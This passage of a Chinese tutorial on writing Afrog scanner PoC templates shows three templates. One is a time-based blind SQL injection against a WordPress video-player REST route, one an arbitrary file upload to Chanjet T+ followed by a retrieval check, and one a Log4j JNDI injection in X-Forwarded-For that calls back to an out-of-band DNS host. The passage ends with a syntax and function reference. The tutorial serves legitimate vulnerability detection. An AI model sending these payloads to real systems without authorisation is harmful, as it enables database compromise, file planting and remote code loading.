复杂组合示例（时间盲注）：
```yaml
id: sqli-time
info:
  name: 时间盲注
  author: your-name
  severity: high

rules:
  r0:
    request:
      method: GET
      path: /?rest_route=/h5vp/v1/view/1&id=1%27+AND+(SELECT+1+FROM+(SELECT(SLEEP(10)))a)--+
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'created_at') &&
      response.body.bcontains(b'video_id') &&
      response.latency <= 12000 &&  
      response.latency >= 10000
  r1:
    request:
      method: GET
      path: /?rest_route=/h5vp/v1/view/1&id=1%27+AND+(SELECT+1+FROM+(SELECT(SLEEP(6)))a)--+
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'created_at') &&
      response.body.bcontains(b'video_id') &&
      response.latency <= 8000 &&  
      response.latency >= 6000
  r2:
    request:
      method: GET
      path: /?rest_route=/h5vp/v1/view/1&id=1%27+AND+(SELECT+1+FROM+(SELECT(SLEEP(10)))a)--+
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'created_at') &&
      response.body.bcontains(b'video_id') &&
      response.latency <= 12000 &&  
      response.latency >= 10000
  r3:
    request:
      method: GET
      path: /?rest_route=/h5vp/v1/view/1&id=1%27+AND+(SELECT+1+FROM+(SELECT(SLEEP(6)))a)--+
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'created_at') &&
      response.body.bcontains(b'video_id') &&
      response.latency <= 8000 &&  
      response.latency >= 6000

expression: r0() && r1() && r2() && r3()
```

### 文件上传与验证
实际应用示例（multipart 上传 + 路径访问验证）：
```yaml
id: upload-verify
info:
  name: 文件上传与验证
  author: your-name
  severity: high

set:
  rfilename: randomLowercase(20)
  rbody: randomLowercase(32)
  rboundary: randomLowercase(8)
rules:
  upload:
    request:
      method: POST
      path: /tplus/SM/SetupAccount/Upload.aspx?preload=1
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: |
        ------WebKitFormBoundary{{rboundary}}
        Content-Disposition: form-data; name="File1";filename="{{rfilename}}.html"
        Content-Type: image/jpeg

        {{rbody}}
        ------WebKitFormBoundary{{rboundary}}--
    expression: response.status == 200
  verify:
    request:
      method: GET
      path: /tplus/SM/SetupAccount/images/{{rfilename}}.html
    expression: response.status == 200 && response.body.bcontains(bytes(rbody))
expression: upload() && verify()
```

### Log4j JNDI 检测
实际应用示例（参考官方模板）：
```yaml
id: log4j-jndi-check
info:
  name: Log4j JNDI 检测
  author: your-name
  severity: critical

rules:
  r0:
    request:
      method: GET
      path: /websso/SAML2/SSO/vsphere.local?SAMLRequest=
      headers:
        X-Forwarded-For: "${jndi:ldap://{{oob.DNS}}}"
    expression: oobCheck(oob.ProtocolDNS, 5)

expression: r0()
```

---

## 📖 附录

### 语法参考与字段清单
- 顶级键：`id`, `info`, `set`, `rules`, `expression`
- `info` 字段：`name`, `author`, `severity`, `description`, `tags`, `created`, `reference`, `verified`, `requires`, `requires-mode`
- HTTP 请求：`method`, `path`, `headers`, `body`, `follow_redirects`
- Raw HTTP：`raw`
- TCP 请求：`type: tcp`, `host`, `port`, `data`
- 变量引用：`{{var}}`
- 请求变量：`request.url`, `request.url.host`, `request.url.path`, `request.url.query`
- 响应变量：`response.status`, `response.body`, `response.headers`, `response.content_type`, `response.raw_header`, `response.latency`, `response.raw`

### 内置函数清单（常用）
- 编码与转换：`base64`, `base64Decode`, `urlencode`, `urldecode`, `md5`, `hexdecode`, `toUpper`, `toLower`, `substr`, `replaceAll`, `printable`, `faviconHash`, `decimal`, `length`
- 随机与时间：`randomLowercase`, `randomInt`, `timestamp_second`, `year`, `shortyear`, `month`, `day`, `sleep`, `wait`, `repeat`
- 安全与协议：`versionCompare`, `ysoserial`, `aesCBC`, `jndi`, `oobCheck`, `oobEvidence`

日期/时间函数当前均为无参调用：`year()`, `shortyear()`, `month()`, `day()`, `timestamp_second()`。


### 常见问题与最佳实践
- 表达式错误：
  - 使用 `==` 而非 `=`
  - 合理使用逻辑运算符（`&&`、`||`、`!`）
- 高成本 PoC 执行收敛：
  - 弱口令/爆破/默认口令建议使用 `requires`/`requires-mode: strict`，实现“先指纹后执行”，参考：[requires 指纹门控：用法教程与问题答疑](requires-gating-guide)
- 空值防护：
  ```yaml
  expression: response.headers["server"] != "" && response.headers["server"].icontains("server")
  ```
- OOB 交互：
  - `{{oob.DNS}}`, `{{oob.HTTP}}`, `oobCheck(protocol, timeout)` 的组合（推荐：dns=5、http=3）
- 正则转义：
  - 在 YAML 字符串中需双反斜杠 `\\` 表示单个反斜杠
- 与官方一致的术语：
  - 严重性：`critical|high|medium|low|info`
  - 字节判断：`bcontains|ibcontains|bmatches` 等

---

## 结语
通过上述从基础到高级的系统讲解，你可以快速编写可执行、稳定且低误报的 Afrog POC。建议在开发时参考本指南与现有 `pocs/afrog-pocs/` 模板，保持语法与函数使用的一致性。Happy Hunting! 🎯

</div>
</div>
